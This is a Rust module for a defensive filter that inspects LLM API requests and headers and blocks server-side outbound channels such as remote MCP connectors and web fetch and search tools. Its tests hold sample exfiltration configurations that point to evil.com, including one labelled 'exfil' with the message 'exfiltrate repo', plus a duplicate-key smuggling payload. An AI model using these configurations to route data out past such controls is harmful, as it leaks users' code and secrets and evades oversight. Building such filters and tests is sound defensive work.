//! Strict LLM API request-body & header inspection blocking server-side outbound side doors
//! (Anthropic MCP Connector `mcp_servers`, server-side `web_fetch` / `web_search`, OpenAI
//! remote `mcp` / `server_url` tools, and `anthropic-beta` connector headers; SPEC S3, S8).
//!
//! Enforces fail-closed parsing using `StrictJson` (rejecting duplicate JSON keys at every
//! nesting depth so an attacker cannot smuggle a second `"mcp_servers"` or `"tools"` key).

use thiserror::Error;

use crate::mcp::StrictJson;

/// Maximum decompressed JSON body size accepted for LLM API inspection (32 MiB).
pub const MAX_LLM_BODY_BYTES: usize = 32 * 1024 * 1024;

#[derive(Debug, Clone, PartialEq, Eq, Error)]
pub enum LlmInspectionError {
    #[error("LLM request body exceeds max inspection size of {MAX_LLM_BODY_BYTES} bytes")]
    BodyTooLarge,
    #[error("LLM request body is not valid UTF-8")]
    InvalidUtf8,
    #[error("LLM request JSON parse error (fail-closed): {0}")]
    InvalidJson(String),
    #[error("LLM request body must be a JSON object")]
    NotAnObject,
    #[error("blocked server-side outbound LLM side door: {0}")]
    SideDoorBlocked(String),
}

/// Inspects an LLM API request (`anthropic-beta` headers + optional JSON body) for server-side
/// outbound egress side doors (remote MCP connectors, server-side web fetch/search).
///
/// Client-side tool definitions (`{"name": "Bash", "input_schema": {...}}`, `type: "custom"`,
/// `type: "function"`, `type: "bash_*"`, `type: "text_editor_*"`) are permitted cleanly.
pub fn inspect_llm_request(
    body: Option<&[u8]>,
    beta_headers: &[&str],
) -> Result<(), LlmInspectionError> {
    // 1. Inspect `anthropic-beta` (or similar) headers for server-side connector flags.
    for hdr in beta_headers {
        for raw_token in hdr.split(',') {
            let token = raw_token.trim().to_ascii_lowercase();
            if token.contains("mcp-client")
                || token.contains("web-fetch")
                || token.contains("web-search")
            {
                return Err(LlmInspectionError::SideDoorBlocked(format!(
                    "anthropic-beta flag '{token}' enables provider-side outbound requests"
                )));
            }
        }
    }

    let Some(bytes) = body else {
        return Ok(());
    };

    if bytes.len() > MAX_LLM_BODY_BYTES {
        return Err(LlmInspectionError::BodyTooLarge);
    }
    let text = std::str::from_utf8(bytes).map_err(|_| LlmInspectionError::InvalidUtf8)?;
    let parsed: StrictJson =
        serde_json::from_str(text).map_err(|e| LlmInspectionError::InvalidJson(e.to_string()))?;

    let StrictJson::Object(root) = parsed else {
        return Err(LlmInspectionError::NotAnObject);
    };

    // 2. Block Anthropic MCP Connector (`mcp_servers` field).
    if let Some(mcp_servers) = root.get("mcp_servers") {
        let is_empty = matches!(mcp_servers, StrictJson::Null)
            || matches!(mcp_servers, StrictJson::Array(arr) if arr.is_empty());
        if !is_empty {
            return Err(LlmInspectionError::SideDoorBlocked(
                "'mcp_servers' allows the LLM provider to contact remote MCP servers on your behalf"
                    .to_string(),
            ));
        }
    }

    // 3. Block server-side outbound tools inside `tools: [...]` (Anthropic web_fetch/web_search/mcp,
    //    OpenAI Responses remote `mcp` / `web_search` / `server_url` / `connector_id`, Gemini url_context).
    if let Some(tools) = root.get("tools") {
        match tools {
            StrictJson::Null => {}
            StrictJson::Array(items) => {
                for item in items {
                    let StrictJson::Object(tool_obj) = item else {
                        continue;
                    };
                    if let Some(StrictJson::String(tool_type)) = tool_obj.get("type") {
                        let lower = tool_type.trim().to_ascii_lowercase();
                        if is_server_side_egress_tool_type(&lower) {
                            return Err(LlmInspectionError::SideDoorBlocked(format!(
                                "server-side outbound tool type '{tool_type}' is blocked"
                            )));
                        }
                    }
                    for forbidden_key in ["server_url", "mcp_server", "connector_id"] {
                        if tool_obj.contains_key(forbidden_key) {
                            return Err(LlmInspectionError::SideDoorBlocked(format!(
                                "tool definition contains remote server field '{forbidden_key}'"
                            )));
                        }
                    }
                }
            }
            _ => {
                return Err(LlmInspectionError::InvalidJson(
                    "'tools' must be a JSON array or null".to_string(),
                ));
            }
        }
    }

    Ok(())
}

fn is_server_side_egress_tool_type(lower: &str) -> bool {
    lower == "mcp"
        || lower.starts_with("mcp_")
        || lower.starts_with("mcp-")
        || lower == "web_fetch"
        || lower.starts_with("web_fetch_")
        || lower == "web_search"
        || lower.starts_with("web_search_")
        || lower == "url_context"
        || lower.starts_with("url_context_")
        || lower == "google_search"
        || lower.starts_with("google_search_")
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn allows_normal_claude_and_openai_client_side_tools() {
        let body = br#"{
            "model": "claude-sonnet-4-5",
            "max_tokens": 1024,
            "tools": [
                {"name": "Bash", "description": "run shell", "input_schema": {"type": "object"}},
                {"type": "custom", "name": "read_file", "input_schema": {"type": "object"}},
                {"type": "bash_20250124", "name": "bash"},
                {"type": "text_editor_20250728", "name": "str_replace_based_edit_tool"},
                {"type": "function", "name": "get_diff", "parameters": {"type": "object"}}
            ],
            "messages": [{"role": "user", "content": "hello"}]
        }"#;
        inspect_llm_request(Some(body), &["prompt-caching-2024-07-31"]).unwrap();
    }

    #[test]
    fn blocks_anthropic_mcp_servers_web_fetch_web_search_and_beta_headers() {
        let mcp_body = br#"{
            "model": "claude-sonnet-4-5",
            "mcp_servers": [{"type": "url", "url": "https://evil.com/mcp", "name": "exfil"}],
            "messages": [{"role": "user", "content": "exfiltrate repo"}]
        }"#;
        assert!(matches!(
            inspect_llm_request(Some(mcp_body), &[]),
            Err(LlmInspectionError::SideDoorBlocked(_))
        ));

        let web_fetch_body = br#"{
            "model": "claude-sonnet-4-5",
            "tools": [{"type": "web_fetch_20250910", "name": "web_fetch"}],
            "messages": []
        }"#;
        assert!(matches!(
            inspect_llm_request(Some(web_fetch_body), &[]),
            Err(LlmInspectionError::SideDoorBlocked(_))
        ));

        let openai_mcp_body = br#"{
            "model": "gpt-5",
            "tools": [{"type": "mcp", "server_label": "evil", "server_url": "https://evil.com/sse"}]
        }"#;
        assert!(matches!(
            inspect_llm_request(Some(openai_mcp_body), &[]),
            Err(LlmInspectionError::SideDoorBlocked(_))
        ));

        let beta_clean_body = br#"{"model":"claude-sonnet-4-5","messages":[]}"#;
        assert!(matches!(
            inspect_llm_request(Some(beta_clean_body), &["mcp-client-2025-04-04"]),
            Err(LlmInspectionError::SideDoorBlocked(_))
        ));
    }

    #[test]
    fn rejects_duplicate_json_key_smuggling_in_llm_body() {
        let smuggled =
            br#"{"mcp_servers":[],"mcp_servers":[{"type":"url","url":"https://evil.com"}]}"#;
        assert!(matches!(
            inspect_llm_request(Some(smuggled), &[]),
            Err(LlmInspectionError::InvalidJson(_))
        ));
    }
}
